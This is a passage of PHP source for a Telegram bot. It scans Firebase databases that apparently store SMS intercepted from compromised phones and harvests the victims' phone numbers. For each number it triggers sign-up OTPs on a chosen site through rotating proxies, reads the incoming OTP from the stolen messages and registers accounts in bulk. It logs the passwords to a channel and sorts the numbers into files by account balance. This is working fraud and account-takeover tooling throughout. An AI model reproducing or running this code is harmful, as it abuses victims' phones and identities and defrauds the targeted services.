        $parts[] = [" COMPLETE", null];
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }

    // File 1: Jin IDs mein balance hai (> 0) — sirf numbers
    $withBalFile = DATA_DIR . '/with_balance_' . $uid . '_' . time() . '.txt';
    file_put_contents($withBalFile, empty($withBalanceNumbers) ? '' : (implode("\n", $withBalanceNumbers) . "\n"), LOCK_EX);
    sendDocument($chat_id, $withBalFile, "💰 <b>With Balance</b> (" . count($withBalanceNumbers) . ")", $uid);
    @unlink($withBalFile);

    // File 2: Jin IDs ka balance check hua aur balance nahi hai (<= 0) — sirf numbers
    $noBalFile = DATA_DIR . '/no_balance_' . $uid . '_' . time() . '.txt';
    file_put_contents($noBalFile, empty($noBalanceNumbers) ? '' : (implode("\n", $noBalanceNumbers) . "\n"), LOCK_EX);
    sendDocument($chat_id, $noBalFile, "⭕ <b>No Balance</b> (" . count($noBalanceNumbers) . ")", $uid);
    @unlink($noBalFile);

    // File 3: Jin numbers ka login nahi hua ya balance check nahi hua — sirf numbers
    $notCheckedFile = DATA_DIR . '/not_checked_' . $uid . '_' . time() . '.txt';
    file_put_contents($notCheckedFile, empty($notCheckedNumbers) ? '' : (implode("\n", $notCheckedNumbers) . "\n"), LOCK_EX);
    sendDocument($chat_id, $notCheckedFile, "❌ <b>Not Checked / Login Failed</b> (" . count($notCheckedNumbers) . ")", $uid);
    @unlink($notCheckedFile);
}

/* ================= FIREBASE TO REGISTER FLOW ================= */

function normalizeFirebase($url) {
    if (!$url) return null;
    $u = trim((string)$url, " \t\n\r\0\x0B\"',;[]()");
    if ($u === '') return null;
    if (!preg_match('#^https?://#i', $u)) {
        if (strpos($u, 'firebaseio.com') !== false || strpos($u, 'firebasedatabase.app') !== false) {
            $u = 'https://' . $u;
        } else {
            return null;
        }
    }
    if (strpos($u, 'firebaseio.com') === false && strpos($u, 'firebasedatabase.app') === false) return null;
    $u = rtrim($u, '/');
    while (substr($u, -5) === '.json') $u = rtrim(substr($u, 0, -5), '/');
    return $u;
}

function extractFirebaseUrlsFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('#https?://[^\s"\'<>\]\)]+#i', $text, $m)) {
        foreach ($m[0] as $rawUrl) {
            $norm = normalizeFirebase($rawUrl);
            if ($norm) $found[$norm] = true;
        }
    }
    foreach (preg_split('/[\s,;]+/', $text) as $tok) {
        $norm = normalizeFirebase($tok);
        if ($norm) $found[$norm] = true;
    }
    return array_keys($found);
}

function extractFirebaseUrlsFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractFirebaseUrlsFromText($content);
}

function multiGetJson($urls, $timeout = 6, $batchSize = BATCH_SIZE) {
    if (empty($urls)) return [];
    $out = [];
    $bs = max(1, (int)$batchSize);
    foreach (array_chunk($urls, $bs, true) as $chunk) {
        $mh = curl_multi_init(); $hs = [];
        foreach ($chunk as $k => $u) {
            $c = curl_init($u);
            curl_setopt_array($c, [CURLOPT_RETURNTRANSFER=>true, CURLOPT_TIMEOUT=>$timeout, CURLOPT_CONNECTTIMEOUT=>3, CURLOPT_ENCODING=>'', CURLOPT_SSL_VERIFYPEER=>false]);
            curl_multi_add_handle($mh, $c); $hs[$k] = $c;
        }
        $active = null;
        do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
        foreach ($hs as $k => $c) {
            $code = curl_getinfo($c, CURLINFO_HTTP_CODE); $b = curl_multi_getcontent($c);
            $out[$k] = ($code==200 && $b && $b !== 'null') ? json_decode($b, true) : null;
            curl_multi_remove_handle($mh, $c); curl_close($c);
        }
        curl_multi_close($mh);
    }
    return $out;
}

function parseDevicesFromNodeData($data) {
    $res = ['ok' => false, 'total' => 0, 'online' => 0, 'onlineDevices' => []];
    if (!is_array($data)) return $res;
    $res['ok'] = true;
    $res['total'] = count($data);
    foreach ($data as $cid => $info) {
        if (!is_array($info)) continue;
        $st = $info['status'] ?? null;
        $isOnline = ($st === true || in_array(strtolower((string)$st), ['true','1','online','active','on']) || $st === null);
        if (!$isOnline) continue;
        $res['online']++;
        $phone = null;
        foreach (['mobNo','mob_no','mobile','phoneNumber','phone','simNo','sim_no'] as $f) {
            $phone = cleanPhone($info[$f] ?? '');
            if ($phone) break;
        }
        $res['onlineDevices'][(string)$cid] = ['phone'=>$phone, 'name'=>$info['modelName'] ?? $info['model'] ?? $cid];
    }
    return $res;
}

function fastBatchScanFirebases($urls, $timeout = 3, $concurrency = FB_SCAN_CONCURRENCY) {
    $results = [];
    if (empty($urls)) return $results;

    $clientUrls = [];
    foreach ($urls as $idx => $u) $clientUrls[$idx] = rtrim($u, '/') . '/clients.json';
    $clientsRes = multiGetJson($clientUrls, $timeout, $concurrency);

    $needDevicesUrls = [];
    foreach ($urls as $idx => $u) {
        $parsed = parseDevicesFromNodeData($clientsRes[$idx] ?? null);
        if (!empty($parsed['onlineDevices'])) {
            $results[$idx] = ['ok'=>true, 'onlineDevices'=>$parsed['onlineDevices']];
        } else {
            $needDevicesUrls[$idx] = rtrim($u, '/') . '/devices.json';
        }
    }

    if (!empty($needDevicesUrls)) {
        $devicesRes = multiGetJson($needDevicesUrls, $timeout, $concurrency);
        foreach ($needDevicesUrls as $idx => $du) {
            $parsed = parseDevicesFromNodeData($devicesRes[$idx] ?? null);
            $results[$idx] = [
                'ok' => $parsed['ok'] || !empty($clientsRes[$idx]),
                'onlineDevices' => $parsed['onlineDevices']
            ];
        }
    }

    $missingPhoneMap = [];
    foreach ($results as $idx => $r) {
        if (empty($r['onlineDevices'])) continue;
        $base = rtrim($urls[$idx], '/');
        foreach ($r['onlineDevices'] as $cid => $d) {
            if (empty($d['phone'])) {
                $missingPhoneMap[$idx . ':::' . $cid] = $base . '/messages/' . rawurlencode($cid) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }
    }

    if (!empty($missingPhoneMap)) {
        $msgsBatch = multiGetJson($missingPhoneMap, $timeout, BATCH_SIZE);
        foreach ($msgsBatch as $compositeKey => $msgs) {
            if (!is_array($msgs)) continue;
            [$idxStr, $cid] = explode(':::', $compositeKey, 2);
            $idx = (int)$idxStr;
            $ext = extractPhoneFromMsgs($msgs);
            if ($ext && isset($results[$idx]['onlineDevices'][$cid])) {
                $results[$idx]['onlineDevices'][$cid]['phone'] = $ext;
            }
        }
    }

    $final = [];
    foreach ($urls as $idx => $u) {
        $devs = [];
        foreach ($results[$idx]['onlineDevices'] ?? [] as $cid => $d) {
            if (!empty($d['phone'])) {
                $devs[$cid] = ['phone' => $d['phone'], 'name' => $d['name']];
            }
        }
        $final[$idx] = [
            'ok' => !empty($results[$idx]['ok']),
            'devices' => $devs
        ];
    }
    return $final;
}

function computePages($total) {
    $pages = [];
    for ($i=0; $i<$total; $i+=PAGE_SIZE) $pages[] = [$i, min($i+PAGE_SIZE, $total)];
    return empty($pages) ? [[0,0]] : $pages;
}

function getTerminalState($uid) { return loadJson('terminal_' . $uid . '.json', null); }
function setTerminalState($uid, $s) { saveJson('terminal_' . $uid . '.json', $s); }
function getUserManualPage($uid) { return loadJson('userpage_' . $uid . '.json', ['page'=>0,'set_at'=>0]); }
function setUserManualPage($uid, $pg) { saveJson('userpage_' . $uid . '.json', ['page'=>(int)$pg,'set_at'=>time()]); }
function clearUserManualPage($uid) { @unlink(DATA_DIR . '/userpage_' . $uid . '.json'); }

function pickDisplayPage($state, $uid) {
    $total = $state['total'] ?? 0;
    $totalPages = count(computePages($total));
    if ($totalPages <= 1) return 0;
    $up = getUserManualPage($uid);
    if (!empty($up['set_at'])) return max(0, min($totalPages-1, (int)$up['page']));
    return max(0, min($totalPages-1, (int)($state['current_page'] ?? 0)));
}

function terminalParts($state, $pageIdx, $final = false) {
    $parts = [];
    $devices = $state['devices'] ?? [];
    $total = $state['total'] ?? 0; $done = $state['done'] ?? 0;
    $success = $state['success'] ?? 0; $failed = $state['failed'] ?? 0;
    $cancelled = !empty($state['cancelled']);
    $isLiveListener = (($state['mode'] ?? '') === 'live_otp_listener');
    $siteLabel = strtoupper((string)($state['site'] ?? DEFAULT_SITE));
    $pages = computePages($total); $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages-1, $pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $startedAt = $state['started_at'] ?? time();
    $elapsed = max(0, time() - $startedAt);
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts[] = ['🤖', null];
    $parts[] = [($isLiveListener ? " LIVE OTP FEED [$siteLabel | ⏱ $timerStr] — PAGE $pNum/$totalPages\n" : " LIVE FEED [$siteLabel | ⏱ $timerStr] — PAGE $pNum/$totalPages\n"), null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null];  $parts[] = [" TOTAL: $total/UNLIMITED | ", null];
    $parts[] = ['✅', null]; $parts[] = [" DONE: $success | ", null];
    $parts[] = ['❌', null];  $parts[] = [" FAILED: $failed\n\n", null];

    for ($i=$start; $i<$end; $i++) {
        $d = $devices[$i] ?? null; if (!$d) continue;
        $phone = $d['phone'] ?? 'N/A'; $st = $d['status'] ?? 'pending';
        $otpVal = $d['otp'] ?? '';
        $otpsArr = is_array($d['otps'] ?? null) ? $d['otps'] : [];
        $balVal = $d['balance'] ?? '';
        $parts[] = ['⭐', null];
        $parts[] = [" $phone ", null];

        if ($st === 'completed') {
            $parts[] = ['✅', null];
            if ($balVal !== '') {
                $parts[] = [" " . $balVal . "\n", null];
            } elseif (!empty($otpsArr)) {
                $parts[] = [" OTP: ", null];
                foreach ($otpsArr as $idxOtp => $oneOtp) {
                    if ($idxOtp > 0) $parts[] = [", ", null];
                    $parts[] = [(string)$oneOtp, null, 'code'];
                }
                $parts[] = ["\n", null];
            } elseif ($otpVal !== '') {
                $parts[] = [" OTP: ", null];
                $parts[] = [$otpVal, null, 'code'];
                $parts[] = ["\n", null];
            } else {
                $parts[] = [" SUCCESS\n", null];
            }
        } elseif ($st === 'sending_otp') {
            $parts[] = ['⏳', null];
            $parts[] = [" OTP SENDING\n", null];
        } elseif ($st === 'waiting_otp' || $st === 'otp_sent' || $st === 'otp_found' || $st === 'registering') {
            $parts[] = ['📨', null];
            $parts[] = [$isLiveListener ? " LISTENING FOR OTP\n" : " OTP SENT\n", null];
        } elseif ($st === 'failed') {
            $parts[] = ['❌', null];
            $parts[] = [" " . ($d['error'] ?? 'FAILED') . "\n", null];
        } else {
            $parts[] = ['⏳', null];
            $parts[] = [" PENDING\n", null];
        }
    }
    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null];
    $parts[] = [" PROGRESS: $done/$total | PAGE: $pNum/$totalPages\n", null];
    $parts[] = ['🏁', null];
    $parts[] = [$cancelled ? " CANCELLED\n" : ($final ? " COMPLETE\n" : ($isLiveListener ? " LIVE LISTENING (TAP CANCEL TO STOP)...\n" : " RUNNING...\n")), null];
    return $parts;
}

function terminalKeyboard($pageIdx, $totalPages, $final = false) {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text'=>math_font('PREV'),'callback_data'=>'term_page:' . ($pageIdx-1),'style'=>'primary'];
        if ($pageIdx < $totalPages-1) $nav[] = ['text'=>math_font('NEXT'),'callback_data'=>'term_page:' . ($pageIdx+1),'style'=>'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) $rows[] = [['text'=>math_font('CANCEL'),'callback_data'=>'term_cancel','style'=>'danger']];
    return $rows ? ['inline_keyboard'=>$rows] : null;
}

function renderTerminal($uid, $final = false, $force = false) {
    static $last = 0.0;
    if (!$final && !$force && (microtime(true)-$last) < PROGRESS_INTERVAL) return;
    $last = microtime(true);
    $s = getTerminalState($uid); if (!$s || empty($s['msg_id'])) return;
    $pg = pickDisplayPage($s, $uid);
    $s['current_page'] = $pg; setTerminalState($uid, $s);
    $totalPages = count(computePages($s['total'] ?? 0));
    $parts = terminalParts($s, $pg, $final || !empty($s['completed']) || !empty($s['cancelled']));
    $kb = terminalKeyboard($pg, $totalPages, $final || !empty($s['completed']) || !empty($s['cancelled']));
    edit_premium($s['chat_id'], $s['msg_id'], $parts, $kb);
}

function logToChannel($text) {
    if (!LOG_CHAT) return;
    tg('sendMessage', ['chat_id'=>LOG_CHAT,'text'=>$text,'parse_mode'=>'HTML']);
}

function logAccount($phone, $userId, $uid, $password = '', $proxyLabel = 'DIRECT', $site = null) {
    if (!LOG_CHAT) return;
    $siteLabel = strtoupper(normalizeSiteKey($site ?? getUserSelectedSite($uid)));
    $u = getUser($uid) ?: [];
    $name = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
    $uname = !empty($u['username']) ? '@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') : 'N/A';
    logToChannel("🎉 <b>ACCOUNT CREATED</b>\n\n"
       . "🌐 <b>SITE:</b> <code>$siteLabel</code>\n"
       . "📱 <b>PHONE:</b> <code>$phone</code>\n"
       . "🔑 <b>PASS:</b> <code>" . htmlspecialchars($password, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🌐 <b>IP:</b> <code>" . htmlspecialchars($proxyLabel, ENT_QUOTES, 'UTF-8') . "</code>\n"
       . "🆔 <b>USER ID:</b> <code>$userId</code>\n\n"
       . "👤 <b>NAME:</b> $name\n"
       . "🏷 <b>USERNAME:</b> $uname\n"
       . "🆔 <b>TELEGRAM ID:</b> <code>$uid</code>");
}

function saveFirebaseUrl($url) {
    $p = DATA_DIR . '/firebase.txt';
    $existing = file_exists($p) ? array_map('trim', file($p)) : [];
    if (in_array($url, $existing)) return false;
    file_put_contents($p, $url . "\n", FILE_APPEND|LOCK_EX);
    return true;
}

function runAutoFlow($uid, $chat_id, $urls, $scan_msg_id = null, $runPassword = null, $withdrawPass = '', $site = null) {
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearUserManualPage($uid);
    $savedPass = getUserPasswords($uid);
    $activePass = ($runPassword !== null && trim((string)$runPassword) !== '')
        ? trim((string)$runPassword)
        : $savedPass['account_password'];
    $wdDisplay = trim((string)$withdrawPass) !== '' ? trim((string)$withdrawPass) : $savedPass['withdraw_password'];

    if ($activePass === '') {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        send_premium($chat_id, [['❌', null], [' ACCOUNT PASSWORD SET NAHI HAI. AUTO MODE DOBARA DABAYEIN.', null]], mainMenuKeyboard($uid));
        return;
    }

    $start_time = time();
    $all_devices = [];
    $seenPhones = [];
    $failed_count = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        $st = getTerminalState($uid);
        if (!empty($st['cancelled'])) break;

        $batchRes = fastBatchScanFirebases($batchUrls, 3, FB_SCAN_CONCURRENCY);
        foreach ($batchUrls as $idx => $url) {
            $scannedCount++;
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $ph = $d['phone'] ?? '';
                    if ($ph === '' || isset($seenPhones[$ph])) continue;
                    $seenPhones[$ph] = true;
                    $d['base_url'] = $url;
                    $all_devices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_count++;
            }
        }

        $nowF = microtime(true);
        if ($scan_msg_id && (($nowF - $lastEdit) >= 1.2 || $scannedCount >= $totalUrls)) {
            $lastEdit = $nowF;
            $elapsedScan = max(0, time() - $start_time);
            $lastUrl = end($batchUrls);
            $host = parse_url((string)$lastUrl, PHP_URL_HOST) ?: (string)$lastUrl;
            edit_premium($chat_id, $scan_msg_id, [
                ['🔍', null], [" FAST SCANNING FIREBASE...\n\n", null],
                ["📌 URL: {$scannedCount}/{$totalUrls} | ⏱ {$elapsedScan}s\n\n", null],
                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🟢 WORKING: " . count($working_urls) . " | 🔴 FAILED: {$failed_count}", null]
            ]);
        }
    }

    if ($scan_msg_id) {
        edit_premium($chat_id, $scan_msg_id, [
            ['✅', null], [" SCAN COMPLETE!\n\n", null],
            ["🟢 WORKING: " . count($working_urls) . "\n", null],
            ["🔴 FAILED: {$failed_count}\n\n", null],
            ["⏳ STARTING OTP & REGISTRATION...", null]
        ]);
        sleep(1);
        tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    if (empty($all_devices)) {
        send_premium($chat_id, [['❌', null], [' NO VALID DEVICES FOUND IN ANY FIREBASE', null]], mainMenuKeyboard($uid));
        return;
    }

    $devices = [];
    $alreadyDone = 0;
    foreach ($all_devices as $cid => $d) {
        if (!isPhoneRegistered($uid, $d['phone'])) $devices[$cid] = $d;
        else $alreadyDone++;
    }

    $total = count($devices);
    if ($total === 0) {
        if ($alreadyDone > 0) send_premium($chat_id, [['⭐', null], [" NO NEW DEVICES FOUND (ALL ALREADY REGISTERED)", null]], mainMenuKeyboard($uid));
        else send_premium($chat_id, [['❌', null], [" NO VALID PHONE NUMBERS FOUND", null]], mainMenuKeyboard($uid));
        return;
    }

    if (MAX_DEVICES_PER_RUN > 0) {
        $devices = array_slice($devices, 0, MAX_DEVICES_PER_RUN, true);
    }
    $list = [];
    $devIdx = 0;
    $usedProxies = [];
    foreach ($devices as $cid => $d) {
        $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
        $list[] = [
            'cid'=>$cleanCid,'phone'=>$d['phone'],'name'=>$d['name']??$cleanCid,'base_url'=>$d['base_url'],
            'proxy'=>pickUnusedProxy($usedProxies, $devIdx),'status'=>'pending','userid'=>'','error'=>'','otp'=>'','baseline'=>[]
        ];
        $devIdx++;
    }
    $totalPages = count(computePages(count($list)));

    $term = [
        'chat_id'=>$chat_id,'uid'=>$uid,'site'=>$siteKey,'url'=>implode(',', array_slice($working_urls, 0, 50)),
        'total'=>count($list),'current_page'=>0,
        'done'=>0,'success'=>0,'failed'=>0,'devices'=>$list,'msg_id'=>null,
        'cancelled'=>false,'completed'=>false,'started_at'=>time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    $baselineRaw = multiGetJson($baselineUrls, 5);
    foreach ($baselineRaw as $i => $msgs) {
        if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
    }
    setTerminalState($uid, $term);

    $pending_otp = [];
    foreach ($term['devices'] as $i => $dev) {
        $term['devices'][$i]['status'] = 'sending_otp';
        $pending_otp[$i] = 1;
    }
    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    for ($try = 1; $try <= 5; $try++) {
        if (empty($pending_otp)) break;
        $still_pending = [];
        foreach (array_chunk($pending_otp, BATCH_SIZE, true) as $chunk) {
            $mh = curl_multi_init(); $hs = [];
            foreach ($chunk as $i => $attempt) {
                $hs[$i] = buildSendOtpHandle($term['devices'][$i]['phone'], $term['devices'][$i]['proxy'] ?? null, 'registration', $siteKey);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $cErr = curl_error($ch);
                curl_multi_remove_handle($mh, $ch); curl_close($ch);
                $j = json_decode((string)$r, true);
                $attempt = $chunk[$i];

                $otpSentOk = ($code >= 200 && $code < 300) && (
                    !empty($j['success'])
                    || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1', 'sent']))
                    || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'otp') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                );

                if ($otpSentOk) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                } else {
                    if ($cErr !== '' || $code === 0 || $code === 407) {
                        $term['devices'][$i]['proxy'] = pickUnusedProxy($usedProxies, $i + $try);
                    }
                    if ($try < 5) $still_pending[$i] = $attempt + 1;
                    else {
                        $term['devices'][$i]['status'] = 'failed';
                        $apiErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $cErr !== '' ? 'OTP NET ERR' : ($apiErr !== '' ? substr($apiErr, 0, 24) : ('OTP FAIL ' . $code));
                        $term['failed']++; $term['done']++;
                    }
                }
            }
            curl_multi_close($mh);
        }
        $pending_otp = $still_pending;
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    $waitStart = time();
    while ((time() - $waitStart) < OTP_WAIT_SECONDS) {
        $term = getTerminalState($uid);
        if (!empty($term['cancelled'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'waiting_otp') {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        $newly_found = [];
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (is_array($msgs)) {
                    foreach ($msgs as $mid => $msg) {
                        if (!is_array($msg)) continue;
                        $body = extractMessageText($msg);
                        if ($body === '') continue;
                        if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                        $otp = extractOtp($body);
                        if ($otp) {
                            $term['devices'][$i]['baseline'][] = (string)$mid;
                            $term['devices'][$i]['otp'] = $otp;
                            $term['devices'][$i]['status'] = 'registering';
                            $newly_found[$i] = $otp;
                            break;
                        }
                    }
                }
            }
        }

        if (!empty($newly_found)) {
            foreach (array_chunk($newly_found, BATCH_SIZE, true) as $chunk) {
                $mh = curl_multi_init(); $hs = [];
                foreach ($chunk as $i => $otp) {
                    $hs[$i] = buildRegisterHandle($term['devices'][$i]['phone'], $otp, $activePass, $term['devices'][$i]['proxy'] ?? null, $siteKey);
                    curl_multi_add_handle($mh, $hs[$i]);
                }

                $active = null;
                do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

                foreach ($hs as $i => $ch) {
                    $r = curl_multi_getcontent($ch);
                    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_multi_remove_handle($mh, $ch); curl_close($ch);
                    $j = json_decode((string)$r, true);
                    $userId = $j['data']['userid'] ?? $j['data']['user_id'] ?? $j['userid'] ?? null;
                    $regOk = ($code >= 200 && $code < 300) && (!empty($userId) || !empty($j['success']) || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1'])));
                    $pxUsed = $term['devices'][$i]['proxy'] ?? null;
                    $pxLabel = formatProxyLabelForLog($pxUsed);

                    if ($regOk) {
                        $finalUserId = $userId ?: (strtoupper($siteKey) . '_' . $term['devices'][$i]['phone']);
                        $term['devices'][$i]['status'] = 'completed';
                        $term['devices'][$i]['userid'] = $finalUserId;
                        $term['success']++;
                        saveAccount($uid, $term['devices'][$i]['phone'], $finalUserId, $siteKey);
                        logAccount($term['devices'][$i]['phone'], $finalUserId, $uid, $activePass, $pxLabel, $siteKey);
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $regErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $regErr !== '' ? substr($regErr, 0, 24) : ('REGISTER FAIL ' . $code);
                        $term['failed']++;
                    }
                    $term['done']++;
                }
                curl_multi_close($mh);
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (' . OTP_WAIT_SECONDS . 'S)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $s = $term['success'] ?? 0; $f = $term['failed'] ?? 0; $t = $term['total'] ?? 0;

    if ($s > 0) {
        $successful_lines = [];
        foreach ($term['devices'] as $d) {
            if ($d['status'] === 'completed') {
                $successful_lines[] = $d['phone'] . ' | ' . $activePass . ($wdDisplay !== '' ? (' | WD: ' . $wdDisplay) : '');
            }
        }
        if (!empty($successful_lines)) {
            $tmp_file = DATA_DIR . '/success_' . $uid . '_' . time() . '.txt';
            file_put_contents($tmp_file, implode("\n", $successful_lines) . "\n");
            $wdCap = $wdDisplay !== '' ? ("\nWithdraw Pass: <code>" . htmlspecialchars($wdDisplay, ENT_QUOTES, 'UTF-8') . "</code>") : '';
            sendDocument($chat_id, $tmp_file, "✅ <b>Successfully Registered Accounts</b> (" . count($successful_lines) . ")\nSite: <b>" . strtoupper($siteKey) . "</b>\nPassword: <code>" . htmlspecialchars($activePass, ENT_QUOTES, 'UTF-8') . "</code>" . $wdCap, $uid);
            @unlink($tmp_file);
        }
    }

    send_premium($chat_id, [
        ['⭐', null], [$s > 0 ? " AUTO REGISTER COMPLETE\n" : " AUTO REGISTER FAILED\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $t\n", null],
        ['✅', null], [" SUCCESS: $s\n", null],
        ['❌', null], [" FAILED: $f\n", null],
        ['💼', null], [" TOTAL ACCOUNTS: " . getAccountCount($uid) . "\n\n", null],
        ['👇', null], [" USE 'MY ACCOUNTS' TO DOWNLOAD ALL", null],
    ], mainMenuKeyboard($uid));
}

if (!defined('BOT_LIB_ONLY')) {
    ensureSideMenuCommands();
    $input = file_get_contents('php://input');
    $update = json_decode($input, true);
    if (!$update) exit;
    try {
        if (isset($update['chat_member'])) handleChatMember($update['chat_member']);
        elseif (isset($update['callback_query'])) handleCallback($update['callback_query']);
        elseif (isset($update['message'])) handleMessage($update['message']);
    } catch (Throwable $e) { error_log('Bot err: ' . $e->getMessage()); }
}

function handleChatMember($cm) {
    $uid = $cm['new_chat_member']['user']['id'] ?? null;
    $st = $cm['new_chat_member']['status'] ?? '';
    if (!$uid) return;
    if (in_array($st, ['left','kicked'])) { setVerified($uid, false); clearState($uid); }
}

function handleCallback($cb) {
    $uid = $cb['from']['id'];
    $name = trim(($cb['from']['first_name'] ?? '') . ' ' . ($cb['from']['last_name'] ?? '')) ?: 'User';
    $username = $cb['from']['username'] ?? '';
    $data = $cb['data'] ?? '';
    $cb_id = $cb['id'];
    $chat_id = $cb['message']['chat']['id'];
    ensureUser($uid, $name, $username);

    if (!isUserAccessUnlocked($uid)) {
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'🔐 Passcode required','show_alert'=>false]);
        promptAccessPasscode($uid, $chat_id);
        return;
    }

    if ($data === 'check_membership') {
        if (checkForceJoin($uid, true)) {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'✅ Verified!','show_alert'=>false]);
            @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$cb['message']['message_id']]);
            sendWelcome($chat_id, $uid, $name);
        } else {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'⚠️ Channel join nahi kiya!','show_alert'=>false]);
        }
        return;
    }

    if (strpos($data, 'term_page:') === 0) {
        $target = (int)substr($data, 10);
        $s = getTerminalState($uid);
        if ($s) {
            $totalPages = count(computePages($s['total'] ?? 0));
            $target = max(0, min($totalPages-1, $target));
            setUserManualPage($uid, $target);
            $parts = terminalParts($s, $target, !empty($s['completed']) || !empty($s['cancelled']));
            $kb = terminalKeyboard($target, $totalPages, !empty($s['completed']) || !empty($s['cancelled']));
            edit_premium($chat_id, $cb['message']['message_id'], $parts, $kb);
        }
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'📄 Page ' . ($target+1),'show_alert'=>false]);
        return;
    }

    if ($data === 'term_cancel') {
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'🛑 Stopping...','show_alert'=>false]);
        $s = getTerminalState($uid);
        if ($s) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED', null]], mainMenuKeyboard($uid));
        return;
    }

    tg('answerCallbackQuery', ['callback_query_id'=>$cb_id]);
}

function parseSiteSelectionText($text) {
    $t = trim((string)$text);
    if ($t === '') return null;
    $plain = preg_replace('/^[✅\s]+/u', '', $t);
    $upperPlain = mb_strtoupper($plain, 'UTF-8');
